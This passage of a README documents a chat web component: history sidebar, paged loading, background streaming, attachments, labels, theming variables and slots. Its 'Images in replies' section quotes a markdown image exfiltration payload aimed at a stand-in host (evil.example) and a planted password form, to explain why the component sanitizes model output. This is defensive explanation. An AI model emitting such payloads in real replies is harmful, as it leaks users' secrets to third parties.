list of past chats or decide where they're saved — that's your app's job (you
already have a database, an account, or `localStorage`). Instead it gives you
exactly what you need to build a ChatGPT-style history yourself:

- **`show-aside`** turns on a sidebar column, and the **`aside` slot** is where
  your conversation list goes. It lives inside the shadow DOM, so your theming
  (CSS variables) applies to it.
- **`ai-chat:new-chat`** fires when the New-chat button is clicked. Its
  `detail.messages` is the outgoing conversation, so you can save it before the
  component clears itself. (Call `preventDefault()` to keep the messages.)
- Switch conversations by setting **`chat.messages = savedConversation`**.
- On a narrow chat the sidebar becomes a **drawer** — see below.

That's the whole pattern — a minimal history in ~20 lines:

```html
<ai-chat id="chat" show-aside>
  <div slot="aside" id="history"></div>
</ai-chat>
```

```js
const list = document.getElementById('history');
const conversations = [{ id: 1, title: 'First chat', messages: [] }];
let activeId = 1;

// Render your own conversation list into the aside slot.
function render() {
  list.innerHTML = '';
  for (const c of conversations) {
    const b = document.createElement('button');
    b.textContent = c.title;
    b.onclick = () => switchTo(c.id);
    list.appendChild(b);
  }
}

// Save the current chat, then let the component start a fresh one.
chat.addEventListener('ai-chat:new-chat', (e) => {
  const current = conversations.find((c) => c.id === activeId);
  if (current) current.messages = e.detail.messages;      // persist however you like
  const id = Date.now();
  conversations.unshift({ id, title: 'New chat', messages: [] });
  activeId = id;
  chat.conversationId = String(id);   // tag it, so a background reply can find its way home
  render();
});

// Click a past conversation to load it.
function switchTo(id) {
  const current = conversations.find((c) => c.id === activeId);
  if (current) current.messages = [...chat.messages];
  activeId = id;
  chat.conversationId = String(id);
  chat.messages = [...conversations.find((c) => c.id === id).messages];
  render();
}

render();
```

See `examples/playground.html` for a complete, working version (with titles
generated from the first message). Use `aside-side="right"` to put it on the
right, and `--ai-chat-aside-width` / `--ai-chat-aside-bg` to size and color it.

---

## Long conversations (load earlier)

For a long conversation, show only the newest messages and load older ones as
the reader scrolls up — the way ChatGPT and Claude do. The component handles the
scrolling and keeps the reader's place; **you** own the storage and the paging,
so it works with any backend.

```js
const chat = document.querySelector('ai-chat');

// Open a conversation with its newest page.
const page = await api.messages(conversationId, { limit: 30 });
chat.conversationId = conversationId;
chat.messages = page.messages;
chat.hasEarlier = page.hasMore;

// The reader scrolled near the top (or pressed "Load earlier messages").
chat.addEventListener('ai-chat:load-earlier', async (e) => {
  try {
    const older = await api.messages(e.detail.conversationId, {
      before: e.detail.oldest.id, // your cursor
      limit: 30,
    });
    await chat.prependMessages(older.messages);
    chat.hasEarlier = older.hasMore;
  } catch {
    await chat.prependMessages([]); // re-enables the control so they can try again
  }
});
```

- **`has-earlier`** turns it on; clear it when you reach the first message.
- **`load-earlier="button"`** loads only when the button is pressed. The default,
  `scroll`, also loads as the reader nears the top — and keeps loading while the
  history is too short to fill the view.
- `ai-chat:load-earlier` fires **once** until you call `prependMessages()`, so a
  fast scroll never sends duplicate requests. If the conversation on screen
  changes (`conversation-id` or `.messages`) before you answer, the pending load
  is dropped.
- Message `id`s must be unique: the list is keyed by them, so existing messages
  keep their DOM when older ones are added above.
- Style it with `::part(load-earlier)` (the button) and `::part(load-earlier-row)`;
  translate it with the `loadEarlier` / `loadingEarlier` labels.

### On a narrow chat, the sidebar is a drawer

Below `aside-breakpoint` (560px by default) **of the chat's own width** — so a
phone, but also a narrow panel on a desktop — the sidebar would crush the
conversation. It slides over it instead, opened by a built-in toggle in the
header (or floating top-left without one). The backdrop, Esc, or switching
conversation (`conversation-id` changing) closes it; keyboard focus moves into
the drawer and back to whatever opened it — the toggle, or your own button when
you drive it with `aside-open`.

```html
<ai-chat show-aside show-header aside-breakpoint="640"></ai-chat>
```

Drive it yourself with `aside-open` — e.g. from your own "Chats" button, with
`hide-aside-toggle` to drop the built-in one — and listen to
`ai-chat:aside-toggle` `{ open }` to follow it. Close it when the reader picks a
conversation if you don't set `conversation-id`: `chat.asideOpen = false`.
Style it with `--ai-chat-aside-drawer-bg`, `--ai-chat-aside-scrim`,
`::part(aside-toggle)` and `::part(aside-scrim)`; swap the icon with the
`aside-toggle-icon` slot; rename it with the `openAside` / `closeAside` labels.

## Background streaming

Switching conversations while the AI is still answering does **not** cancel the
answer — same as ChatGPT and Claude. The request keeps running, and **switching
back shows it still streaming**, tokens arriving live, as if you'd never left.

All you have to do is tell the component which conversation is on screen, by
setting `conversation-id` whenever you swap `.messages`:

```js
function switchTo(id) {
  chat.conversationId = id;             // ← the one line that makes this work
  chat.messages = load(id);
}
```

That's it. If `id` has a reply in flight, the component re-attaches it and keeps
rendering into the chat; the Stop button comes back too, so the user can
interrupt it now that they can see it.

To **persist** a reply that finishes while the user is elsewhere, listen for
`ai-chat:background-message`:

```js
chat.addEventListener('ai-chat:background-message', (e) => {
  const { conversationId, message, done } = e.detail;
  if (!done) return;                    // per-token progress; ignore for storage
  save(conversationId, message);        // the finished reply (check message.error)
});
```

Use `chat.isGenerating(id)` to mark a row in your history list as still working —
the playground shows a small pulsing dot. Update that marker **in place** on the
per-token events; don't rebuild the list DOM per token, or a token landing
between mousedown and mouseup replaces the row under the cursor and the click is
lost (the playground's `syncDots()` shows the pattern).

Details worth knowing:

- **`conversationId` is the id that was active when that turn was *sent***, not
  the one on screen now — that's what makes it usable as a storage key.
- The event fires **only** for replies whose conversation you left. A reply in
  the conversation you're looking at settles normally via `ai-chat:message`.
- **Errors still settle**: a background stream that fails fires `done: true` with
  `message.error` set. It does *not* fire `ai-chat:error`, since there's no
  visible conversation for that error to belong to.
- **`stop()` always cancels** (so do the Stop button and <kbd>Esc</kbd>). Only an
  implicit switch or `clear()` detaches — pressing Stop means you don't want the
  reply at all, and it cancels a background reply too when you're viewing it.
- **New-chat drops the id.** `clear()` starts a genuinely new conversation, so it
  clears `conversationId` rather than letting the empty chat adopt the outgoing
  conversation's stream. Assign your own id on `ai-chat:new-chat`.
- **Removing the element cancels everything.** Detached streams are aborted on
  disconnect, so a background reply never outlives the component.
- The component still owns exactly **one visible conversation** — you own history
  and storage, as always. It holds a background reply only until it settles.

To get the old behavior — cancel the request the moment you switch away — set
`abort-on-switch`:

```html
<ai-chat abort-on-switch></ai-chat>
```

---

## The composer (input box)

The composer is one rounded box: the textarea on top, and a **bottom action row**
with the send button on the right. Two slots let you add your own buttons to that
row — for attachments, a mic, text-to-speech, anything — with no layout work:

```html
<ai-chat>
  <!-- left side of the action row -->
  <button slot="composer-actions-start" title="Attach">📎</button>
  <!-- right side, before the send button -->
  <button slot="composer-actions-end" title="Voice">🎤</button>
</ai-chat>
```

The input grows with its content up to `--ai-chat-input-max-height` (default
200px), then scrolls internally. Style the box via the `composer-box` part and
the row via `composer-actions` / `composer-actions-start` / `composer-actions-end`.

**Keyboard:** **Enter** sends, **Shift+Enter** inserts a newline, and **Esc**
stops an in-flight response (same as the stop button; works from anywhere inside
the widget).

---

## Attachments

Off by default. Add `allow-attachments` and you get a built-in attach button in
the composer, plus **drag-drop** and **paste** (paste a screenshot straight into
the input) — all three funnel through the same pipeline:

```html
<ai-chat allow-attachments accept="image/*"></ai-chat>
```

That's the whole zero-code path: **images are sent to the built-in OpenAI /
Anthropic adapters automatically** (as the provider's native image format), so an
image + a question just works with no server.

Configure it:

| Attribute             | Default   | What it does                                   |
| --------------------- | --------- | ---------------------------------------------- |
| `allow-attachments`   | `false`   | Turns the feature on (button + paste + drag).  |
| `hide-attach-button`  | `false`   | Keep paste + drag but hide the built-in button (see below). |
| `accept`              | `image/*` | Allowed file types (standard `accept` syntax: `image/*`, `.pdf`, `image/png,application/pdf`, `*`). |
| `max-attachments`     | `5`       | Max files per message.                         |
| `max-attachment-size` | `0`       | Max bytes per file (`0` = no cap).             |

### Images in replies

A reply is model output, and a model can be talked into writing anything —
including an image whose URL carries data out of the page the moment it shows
(`![](https://evil.example/?d=<secret>)`, "markdown image exfiltration"). So by
default **nothing in a rendered message loads a URL by itself**: images show as
their alt text, and `style` attributes and tags, `srcset`, media, SVG images and
image inputs are stripped. Links get `rel="noopener noreferrer"`. A reply can't
collect input either: forms and their controls (`form`, `textarea`, `select`,
text inputs…) are removed and their text kept, so a planted "re-enter your
password" form can't post anything anywhere. Markdown task-list checkboxes stay.

If your replies genuinely need pictures, opt in and allowlist where they may
come from:

```html
<ai-chat allow-images image-hosts="https://cdn.example.com/ https://images.example.org/assets/"></ai-chat>
```

Only `https:` URLs that start with one of the prefixes load, and they load with
`referrerpolicy="no-referrer"`. `allow-images` without `image-hosts` allows any
`https:` image — only do that if you trust everything your model reads.

### Paste/drag without the button

`allow-attachments` gives you the attach button **and** paste/drag together. If
you want paste-a-screenshot and drag-drop but **not** the built-in button — say
you're providing your own trigger — add `hide-attach-button`:

```html
<ai-chat allow-attachments hide-attach-button></ai-chat>
```

Paste and drag keep working; the button is gone. To open the picker from your own
button, call `chat.openFilePicker()` (e.g. from a button you slot into
`composer-actions-start`).

### What reaches the AI

The UI accepts **whatever `accept` allows**, but only **images** are auto-sent to
the built-in adapters — the OpenAI/Anthropic *streaming chat* APIs accept images
directly, but have no standard slot for a PDF or other document. Non-image files
still render in the UI and reach your code via `ai-chat:submit` (with the raw
`File` on each attachment), so if you run **your own backend** (via
`functionAdapter`) you can process a PDF there — exactly how Claude.ai does it
(its server extracts the document before the model sees it).

### Uploading to your own storage

By default attachments are inline `data:` URLs — fine for images going straight
to a model. If you'd rather upload files to storage and send a URL instead, listen
for the cancelable **`ai-chat:attach`** event, upload, and swap the `url`:

```js
chat.addEventListener('ai-chat:attach', async (e) => {
  for (const att of e.detail.attachments) {
    const url = await uploadToMyStorage(att.file); // att.file is the raw File
    att.url = url;                                  // sent instead of the data URL
  }
});
```

Rejected files (wrong type / too large / too many) fire
**`ai-chat:attach-rejected`** with `{ file, reason, message }` so you can surface
an error. Style the tray and chips via the `composer-attachments`,
`attachment-chip`, `attachment-remove`, `message-attachments`, and
`message-attachment` parts; replace the button icon via the `attach-icon` slot.

### Files in a reply

A reply can hand the reader a file, the way ChatGPT and Claude do: give the
assistant message a `kind: 'file'` attachment and it renders as a card BELOW the
text — icon, name, and an optional `detail` line. With a `url` (`https:`, `http:`,
`blob:` or `data:`) the card is a download link; without one it is a button, and
`ai-chat:attachment-click` is where you make the file. Set `busy: true` while you
do — the card reads the `preparingFile` label and can't be pressed — then clear it.

```js
const card = { id: 'export', kind: 'file', mimeType: 'text/csv', name: 'unpaid.csv',
  size: 0, url: '', detail: 'CSV · 23 rows' };
chat.addEventListener('ai-chat:attachment-click', async (e) => {
  if (e.detail.attachment.id !== 'export') return;
  setBusy(true);                     // re-assign .messages with busy: true on the card
  try { await buildAndDownload(); } finally { setBusy(false); }
});
```

Style it with the `file-card`, `file-card-name` and `file-card-detail` parts;
`openFile` (uses `{name}`) is its accessible name. Files on a sent message stay
above its text, as cards too.

---

## Labels & i18n

Every user-facing and accessibility string lives in one `labels` object. Override
only what you need — the rest keep their defaults. This is also the single hook
for translation.

```js
chat.labels = {
  userName: 'Tú',
  assistantName: 'Asistente',
  emptyHeading: '¿En qué puedo ayudarte?',
  emptyBody: '',
  copy: 'Copiar',
  copied: '¡Copiado!',
  typing: 'El asistente está escribiendo',
  send: 'Enviar mensaje',
  stop: 'Detener',
  jumpToLatest: 'Ir al último mensaje',
  inputLabel: 'Mensaje',
  messagesRegion: 'Mensajes del chat',
  headerTitle: 'Chat',
  clearChat: 'Nuevo chat',
  retry: 'Reintentar',
  emptyResponse: 'Sin respuesta.',
  // Per-message action buttons (copy / edit):
  copyMessage: 'Copiar mensaje',
  edit: 'Editar',
  saveEdit: 'Guardar',
  cancelEdit: 'Cancelar',
  // Image preview ({name} is replaced with the file name):
  previewImage: 'Ver {name}',
  // A file card in a reply ({name} is the file name):
  openFile: 'Abrir {name}',
  preparingFile: 'Preparando…',
  closePreview: 'Cerrar vista previa',
  // Top of a long conversation (has-earlier):
  loadEarlier: 'Cargar mensajes anteriores',
  loadingEarlier: 'Cargando mensajes anteriores…',
  // The sidebar drawer on a narrow chat:
  openAside: 'Mostrar conversaciones',
  closeAside: 'Ocultar conversaciones',
  // A reply's reasoning ({duration} is e.g. "12s" or "1m 5s"):
  thinking: 'Pensando…',
  thoughtFor: 'Pensó durante {duration}',
  thoughtProcess: 'Razonamiento',
  // Tool calls:
  toolPending: 'Preparando…',
  toolRunning: 'Ejecutando…',
  toolSuccess: 'Listo',
  toolError: 'Falló',
  toolIncomplete: 'No terminó',
  toolNotRun: 'No ejecutada',
  toolInput: 'Entrada',
  toolOutput: 'Resultado',
  moreCharacters: '… y {count} caracteres más. Copiar los incluye todos.',
  // Attachment strings ({name} is replaced with the filename):
  attach: 'Adjuntar archivos',
  removeAttachment: 'Quitar adjunto',
  attachTooLarge: '{name} es demasiado grande.',
  attachWrongType: '{name} no es un tipo de archivo permitido.',
  attachTooMany: 'Demasiados adjuntos.',
};
```

---

## Theming

Everything is a CSS custom property. **The easiest theming is one line:**

```css
ai-chat {
  --ai-chat-accent: #0d9488; /* cascades to buttons, user bubble, focus, links */
}
```

More knobs (all optional):

```css
ai-chat {
  /* Colors */
  --ai-chat-bg: #fff;
  --ai-chat-fg: #1a1a1a;
  --ai-chat-assistant-bg: #f3f4f6;
  --ai-chat-user-bg: var(--ai-chat-accent);

  /* Corners — ONE knob (--ai-chat-radius, default 8px) rounds every inner
     element together: bubbles, input, code blocks, buttons, avatars. */
  --ai-chat-radius: 8px;          /* 0 = sharp corners everywhere */
  --ai-chat-outer-radius: var(--ai-chat-radius); /* the whole widget's own frame; 0 = square */
  /* Per-surface overrides, each defaulting to --ai-chat-radius: */
  --ai-chat-bubble-radius: var(--ai-chat-radius);
  --ai-chat-input-radius: var(--ai-chat-radius);
  --ai-chat-button-radius: var(--ai-chat-radius);  /* e.g. 50% for circular buttons */

  /* Borders — set to 0 to remove */
  --ai-chat-border-width: 1px;
  --ai-chat-input-border-width: 1px;

  /* Sizing */
  --ai-chat-max-width: 760px;
  --ai-chat-avatar-size: 32px;
  --ai-chat-show-avatars: grid;   /* 'none' to force-hide avatars even if slotted */
  --ai-chat-font-size: 15px;

  /* Input & send button */
  --ai-chat-input-max-height: 200px;  /* how tall the input grows before scrolling */
  --ai-chat-send-size: 34px;          /* the send/stop button inside the box */
  --ai-chat-send-radius: var(--ai-chat-button-radius);

  /* History sidebar (only shown with show-aside) */
  --ai-chat-aside-width: 260px;
  --ai-chat-aside-bg: transparent;
  --ai-chat-aside-padding: 12px;
}
```

> **Corner radius:** every rounded corner derives from `--ai-chat-radius` (8px),
> so changing that one value restyles the whole component consistently. The
> component's _outer_ frame is rounded by default too (`--ai-chat-outer-radius`
> follows `--ai-chat-radius`); set it to `0` for a square frame when your own
> surrounding container already rounds/clips the widget.

> Avatars only appear when you provide a `*-avatar` slot; the column collapses
> otherwise. `--ai-chat-show-avatars: none` force-hides them even when slotted.

### All CSS variables

Every knob, grouped. All are optional — each has a sensible default and most
derive from a parent (e.g. every radius follows `--ai-chat-radius`), so you
usually set just a few.

**Colors**

| Variable                 | Default (light) | Controls                                      |
| ------------------------ | --------------- | --------------------------------------------- |
| `--ai-chat-bg`           | `#ffffff`       | Widget background                             |
| `--ai-chat-fg`           | `#1a1a1a`       | Main text                                     |
| `--ai-chat-muted`        | `#6b7280`       | Secondary text (timestamps, meta)             |
| `--ai-chat-border`       | `#e5e7eb`       | All borders / dividers                        |
| `--ai-chat-accent`       | `#4f46e5`       | Buttons, focus ring, links, user bubble       |
| `--ai-chat-accent-fg`    | `#ffffff`       | Text/icon on the accent                       |
| `--ai-chat-user-bg`      | `= accent`      | User bubble background                        |
| `--ai-chat-user-fg`      | `= accent-fg`   | User bubble text                              |
| `--ai-chat-assistant-bg` | `#f3f4f6`       | Assistant bubble bg (with `assistant-bubble`) |
| `--ai-chat-assistant-fg` | `#1a1a1a`       | Assistant text                                |
| `--ai-chat-code-bg`      | `#0d1117`       | Code block background                         |
| `--ai-chat-code-fg`      | `#e6edf3`       | Code block text                               |
| `--ai-chat-error`        | `#dc2626`       | Error text + retry button                     |

Dark mode swaps `bg`, `fg`, `muted`, `border`, `assistant-bg`, `assistant-fg`
automatically (via `theme` / the OS). Override those same vars under
`ai-chat[theme="dark"]` to customize the dark palette.

**Keyboard focus ring** — shown only for keyboard focus (`:focus-visible`),
never on a mouse click. Subtle by default; tune it to taste.

| Variable                  | Default                     | Controls                                   |
| ------------------------- | --------------------------- | ------------------------------------------ |
| `--ai-chat-focus-color`   | `= accent, softened to 55%` | Ring color on every focusable control      |
| `--ai-chat-focus-width`   | `2px`                       | Ring thickness (`0` removes it)            |
| `--ai-chat-focus-offset`  | `2px`                       | Gap between the control and the ring        |

**Borders** (set any to `0` to remove)

| Variable                          | Default          | Controls                          |
| --------------------------------- | ---------------- | --------------------------------- |
| `--ai-chat-border-width`          | `1px`            | Base width; the others inherit it |
| `--ai-chat-input-border-width`    | `= border-width` | Composer box border               |
| `--ai-chat-composer-border-width` | `0`              | Divider above the composer        |
| `--ai-chat-header-border-width`   | `= border-width` | Divider under the header          |
| `--ai-chat-code-border-width`     | `= border-width` | Code block border                 |
| `--ai-chat-table-border-width`    | `= border-width` | Markdown table frame and row rules |

**Reply content** (markdown in replies; defaults derive from the palette, so dark mode follows)

| Variable                        | Default                     | Controls                                      |
| ------------------------------- | --------------------------- | --------------------------------------------- |
| `--ai-chat-table-header-bg`     | `fg 5%`                     | Table header row background                   |
| `--ai-chat-table-header-fg`     | `= muted`                   | Table header text                             |
| `--ai-chat-table-row-divider`   | `= border`                  | Rule between table rows (no vertical rules)   |
| `--ai-chat-table-stripe-bg`     | `transparent`               | Every other body row (set a tint for stripes) |
| `--ai-chat-table-cell-padding`  | `6px 12px`                  | Table cell padding                            |
| `--ai-chat-table-radius`        | `= radius-sm`               | Table outer frame corners                     |
| `--ai-chat-link-color`          | `= accent`                  | Links                                         |
| `--ai-chat-link-hover-color`    | `accent 75% + fg`           | Links on hover                                |
| `--ai-chat-strong-fg`           | `inherit`                   | **Bold** text                                 |
| `--ai-chat-heading-fg`          | `inherit`                   | Headings (h1-h6, sized for a chat reply)      |
| `--ai-chat-marker-color`        | `= muted`                   | List bullets and numbers                      |
| `--ai-chat-blockquote-border`   | `= border`                  | Blockquote left rule                          |
| `--ai-chat-reasoning-color`     | `= muted`                   | Reasoning toggle and text                     |
| `--ai-chat-reasoning-font-size` | `0.92em`                    | Reasoning toggle and text size                |
| `--ai-chat-reasoning-border-color` | `= border`               | Rule beside opened reasoning                  |
| `--ai-chat-reasoning-max-height` | `320px`                    | Opened reasoning scrolls past this height     |
| `--ai-chat-tool-bg`             | `fg 3%`                     | Tool-call row background                      |
| `--ai-chat-tool-border-color`   | `= border`                  | Tool-call row border                          |
| `--ai-chat-tool-radius`         | `= radius`                  | Tool-call row corners                         |
| `--ai-chat-tool-font-size`      | `0.9em`                     | Tool-call row text size                       |
| `--ai-chat-tool-running-color`  | `= accent`                  | Spinner while a call runs                     |
| `--ai-chat-tool-success-color`  | `#16a34a`                   | Tick on a finished call                       |
| `--ai-chat-tool-error-color`    | `= error`                   | Icon, state and message of a failed call      |
| `--ai-chat-tool-output-max-height` | `320px`                  | Input/result blocks scroll past this height   |

Tables use tabular numerals so money and counts line up, and honour markdown
column alignment (`|--:|` right-aligns a number column).

**Corner radius** (all inherit `--ai-chat-radius`)

| Variable                  | Default           | Controls                                     |
| ------------------------- | ----------------- | -------------------------------------------- |
| `--ai-chat-radius`        | `8px`             | Master radius — everything derives from this |
| `--ai-chat-outer-radius`  | `= radius`        | The widget's own outer frame (`0` = square)  |
| `--ai-chat-bubble-radius` | `= radius`        | Message bubbles                              |
| `--ai-chat-input-radius`  | `= radius`        | Composer box                                 |
| `--ai-chat-button-radius` | `= radius`        | Buttons (e.g. `50%` = circular)              |
| `--ai-chat-send-radius`   | `= button-radius` | Send/stop button                             |
| `--ai-chat-new-chat-radius` | `= button-radius` | Full-width New-chat button in the sidebar  |
| `--ai-chat-jump-radius`   | `50%`             | Jump-to-latest button (circular by default)  |
| `--ai-chat-code-radius`   | `= radius`        | Code blocks                                  |
| `--ai-chat-avatar-radius` | `= radius`        | Avatars                                      |
| `--ai-chat-attachment-radius` | `= radius`    | Attachment chips + inline images             |
| `--ai-chat-action-radius` | `= button-radius` | Per-message action buttons (copy/edit)       |
| `--ai-chat-radius-sm`     | `= radius`        | Small inner corners                          |

> Setting `--ai-chat-button-radius: 50%` for circular icon buttons also reaches
> the sidebar's full-width New-chat button, where `50%` resolves per-axis and
> renders a pill. Set `--ai-chat-new-chat-radius` to keep that one rectangular.

**Fonts & sizing**

| Variable                     | Default           | Controls                                       |
| ---------------------------- | ----------------- | ---------------------------------------------- |
| `--ai-chat-font`             | system UI stack   | Main font family                               |
| `--ai-chat-font-mono`        | system mono stack | Code font family                               |
| `--ai-chat-font-size`        | `15px`            | Base font size                                 |
| `--ai-chat-line-height`      | `1.55`            | Message line height                            |
| `--ai-chat-max-width`        | `760px`           | Max width of messages + composer               |
| `--ai-chat-gap`              | `16px`            | Vertical space between messages                |
| `--ai-chat-avatar-size`      | `32px`            | Avatar width/height                            |
| `--ai-chat-avatar-bg`        | `= assistant-bg`  | Avatar tile behind the picture (`transparent` for a shaped picture) |
| `--ai-chat-button-size`      | `42px`            | Header/floating icon buttons                   |
| `--ai-chat-send-size`        | `34px`            | Send/stop button inside the composer           |
| `--ai-chat-clear-size`       | `32px`            | Compact New-chat icon button (header/floating) |
| `--ai-chat-jump-size`        | `36px`            | Jump-to-latest floating button                 |
| `--ai-chat-input-max-height` | `200px`           | Input grows to here, then scrolls              |
| `--ai-chat-attachment-thumb-size` | `32px`       | Attachment thumbnail size in the composer tray |
| `--ai-chat-attachment-image-max-width` | `320px` | Max width of an inline image in a sent message |
| `--ai-chat-action-size`      | `28px`            | Per-message action button (copy/edit) size     |
| `--ai-chat-action-color`     | `= muted`         | Resting color of the action buttons            |
| `--ai-chat-action-hover-color` | `= fg`          | Action button color on hover                    |
| `--ai-chat-action-hover-bg`  | `fg 8%`           | Action button background on hover              |
| `--ai-chat-preview-backdrop` | `#000 35%`        | Scrim behind the full-size image preview (`0` = none, darker = classic lightbox) |
| `--ai-chat-image-border-width` | `1px`           | Hairline edge on images so a light screenshot still reads on a light chat (`0` removes) |
| `--ai-chat-image-border-color` | `fg 14%`        | Color of that hairline edge                    |
| `--ai-chat-show-avatars`     | `grid`            | `none` force-hides avatars even if slotted     |

**Spacing (padding)**

| Variable                     | Default          | Controls                |
| ---------------------------- | ---------------- | ----------------------- |
| `--ai-chat-bubble-inset-x`   | `14px`           | Horizontal text inset; the name/time label aligns to it |
| `--ai-chat-bubble-padding`   | `6px = inset-x`  | Inside message bubbles (horizontal derives from `bubble-inset-x`) |
| `--ai-chat-input-padding`    | `8px 14px 2px`   | Inside the textarea     |
| `--ai-chat-messages-padding` | `20px 16px 12px` | Around the message list |
| `--ai-chat-messages-scrollbar-gutter` | `stable` | Reserve the scrollbar's width in the message list (`auto` gives it back when nothing scrolls) |
| `--ai-chat-composer-padding` | `12px 16px 16px` | Around the composer     |
| `--ai-chat-header-padding`   | `10px 16px`      | Inside the header bar   |

**Sidebar** (only shown with `show-aside`)

| Variable                  | Default       | Controls             |
| ------------------------- | ------------- | -------------------- |
| `--ai-chat-aside-width`   | `260px`       | Sidebar column width |
| `--ai-chat-aside-bg`      | `transparent` | Sidebar background   |
| `--ai-chat-aside-padding` | `12px`        | Inside the sidebar   |
| `--ai-chat-aside-drawer-bg` | `= bg`        | The drawer's surface on a narrow chat |
| `--ai-chat-aside-scrim` | `rgb(0 0 0 / 0.3)` | Backdrop behind the open drawer |
| `--ai-chat-aside-scrollbar-gutter` | `auto` | Reserve the scrollbar's width in the history list (`stable` keeps it) |

### All `::part()` hooks

For styling that a variable can't reach, target the shadow parts with
`ai-chat::part(name) { … }`:

`layout`, `root`, `aside`, `aside-list`, `header`, `header-slot`, `header-title`,
`clear-button`, `messages`, `message`, `message-user`, `message-assistant`,
`message-system`, `bubble`, `avatar`, `meta`, `name`, `time`,
`message-attachments`, `message-attachment`, `file-card`, `file-card-name`,
`file-card-detail`,
`message-actions`, `action-button`, `copy-button`, `edit-button`,
`preview`, `preview-image`, `preview-close`, `composer`,
`composer-box`, `composer-attachments`, `attachment-chip`, `attachment-remove`,
`composer-actions`, `composer-actions-start`,
`composer-actions-end`, `attach-button`, `input`, `send-button`, `stop-button`,
`jump-button`, `retry-button`, `aside-toggle`, `aside-scrim`, `custom-action`, `load-earlier`, `load-earlier-row`, `empty`,
`empty-icon`, `empty-heading`, `empty-body`, `error`, `empty-response`,
`reasoning`, `reasoning-trigger`, `reasoning-content`, `tool`, `tool-header`,
`tool-status`, `tool-name`, `tool-body`, `tool-input`, `tool-output`, `tool-error`.

`message-actions` is the per-message actions row; `action-button` targets every
button in it, with `copy-button` / `edit-button` for the built-ins specifically.
While a user message is being edited (`show-edit`), the bubble swaps to an
inline editor exposing `message-edit` (the wrapper), `edit-input` (the
textarea), `edit-actions` (the Save/Cancel row), and `edit-save-button` /
`edit-cancel-button`.

Every message row carries `message` **and** a per-role part, so you can style one
side without a `[data-role]` selector:

```css
ai-chat::part(message-user) { text-align: right; }
ai-chat::part(message-assistant) { opacity: 0.95; }
```

`header` is the built-in bar; `header-slot` is the wrapper around it that also
holds your `header` slot content. When you fill that slot, the wrapper keeps the
bar's frame (padding + bottom divider) so your content lines up with the
built-in — style the frame via `header-slot`, the built-in's own row via `header`.

### All slots

Put your own markup in any of these (`<x slot="name">`):

| Slot                               | Replaces / adds                                                       |
| ---------------------------------- | --------------------------------------------------------------------- |
| `assistant-avatar` / `user-avatar` | Avatar for each side (opt-in; column hides if empty)                  |
| `header`                           | The entire top bar                                                    |
| `aside`                            | Your conversation-history list (the sidebar body)                     |
| `aside-toggle-icon`                | Icon of the drawer toggle on a narrow chat                            |
| `empty`                            | The whole empty state                                                 |
| `empty-icon`                       | The empty-state icon (defaults to a chat-bubble SVG; slot to replace) |
| `composer-actions-start`           | Buttons at the left of the input's action row                         |
| `composer-actions-end`             | Buttons at the right, before send                                     |
| `send-icon` / `stop-icon`          | Send / stop button icons                                              |
| `clear-icon` / `retry-icon`        | New-chat / retry button icons                                         |
| `copy-icon` / `edit-icon`          | Per-message copy / edit action-button icons                          |
| `copied-icon`                      | The tick a copy button shows for a moment after a copy               |
| `jump-icon` / `error-icon`         | Jump-to-latest / error icons                                          |
| `attach-icon`                      | Attach-button icon (with `allow-attachments`)                        |

---

## TypeScript

The package ships types. Import them alongside the runtime exports:

```ts
import { AiChat, openAIAdapter } from 'ai-chat-element';
import type {
  ChatMessage,
  ChatTransport,
  StreamChunk,
  Role,
  FinishReason,
  TokenUsage,
  Attachment,
  MessageAction,
  MessageStep,
  ReasoningStep,
  ToolStep,
  ToolState,
  ChatLabels,
} from 'ai-chat-element';

const labels: Partial<ChatLabels> = { assistantName: 'Acme Assistant' };
const transport: ChatTransport = openAIAdapter({ model: 'gpt-6-luna', apiKey: '…' });
```

Adapter option types (`OpenAIAdapterOptions`, `AnthropicAdapterOptions`) are
exported too, from either entry point.

For JSX (React), augment `React.JSX` once so `<ai-chat>` typechecks with its
attributes and a `ref` to the real element type:

```ts
import type { AiChat } from 'ai-chat-element';
import type { DetailedHTMLProps, HTMLAttributes } from 'react';

declare module 'react' {
  namespace JSX {
    interface IntrinsicElements {
      'ai-chat': DetailedHTMLProps<HTMLAttributes<AiChat>, AiChat> & {
        theme?: 'auto' | 'light' | 'dark';
        placeholder?: string;
        'show-header'?: boolean;
        // …other attributes as needed; unknowns still work at runtime.
      };
    }
  }
}
```

> Older setups may expect the pre-React-19 global form
> (`declare global { namespace JSX { … } }`). Target whichever `JSX` namespace
> your React version resolves — the modern one lives under `react`. Remember that
> **properties** (`transport`, `messages`, `labels`) and **custom events**
> (`ai-chat:message`) aren't JSX props: set the former on the element ref and
> subscribe to the latter with `addEventListener` (see [React](#react)).

---

## Local development

```bash
npm install
npm run dev       # starts Vite and opens the examples landing page in your browser
npm run build     # build the package into dist/
npm run typecheck
npm test          # runs the suite in a real Chromium (Playwright)
```

Tests run in a **real browser**, not a simulated DOM — this component's behavior
lives in the Shadow DOM (slot projection, `::slotted`, `:host`), which jsdom and
happy-dom don't reproduce faithfully. `npm run test:watch` re-runs on change.

`npm run dev` opens a landing page linking to the playground:

[`examples/playground.html`](examples/playground.html) — every attribute, all 54
CSS variables, every label and slot, live. It's built to be a real testing
surface, not just a demo:

- **Presets** (ChatGPT-ish, Terminal, Soft/pastel) — one click to a complete look.
- **Generated code** — a drawer showing only what you changed from the defaults,
  as CSS + HTML + JS you can paste straight into your app.
- **Scenarios** for the cases that actually break a chat UI: long streams
  (scroll-follow), a slow first token (typing indicator + stop), empty replies,
  a markdown torture test (wide tables, long tokens, unknown code fences), and
  an XSS/sanitization check.
- **Event log** — see exactly what `ai-chat:submit` / `message` / `error` /
  `new-chat` deliver to your app.
- A working, consumer-owned **history sidebar**.

Runs on a built-in **mock transport** by default; switch **Transport** to
**Ollama** to chat with a **real model running locally**
([Ollama](https://ollama.com), free, no API key).

---

## Using an AI assistant to integrate this?

Paste [`AI_USAGE.md`](AI_USAGE.md) into your AI coding assistant (Claude, Copilot,
Cursor, …) when asking it to wire up `ai-chat-element`. It's a condensed,
assistant-friendly spec of the whole API so your assistant integrates it
correctly without guessing. It ships in the package, so your assistant can read
`node_modules/ai-chat-element/AI_USAGE.md` itself:
[Use with AI](https://ai-chat-element.dev/guide/use-with-ai) has the rule to add
to your project and prompts to copy.

---

## License

[MPL-2.0](LICENSE) (Mozilla Public License 2.0) — a copyleft license: if you
modify the files in this package you must share those changes under the same
license, but you can freely use the component inside your own (including
proprietary) applications.
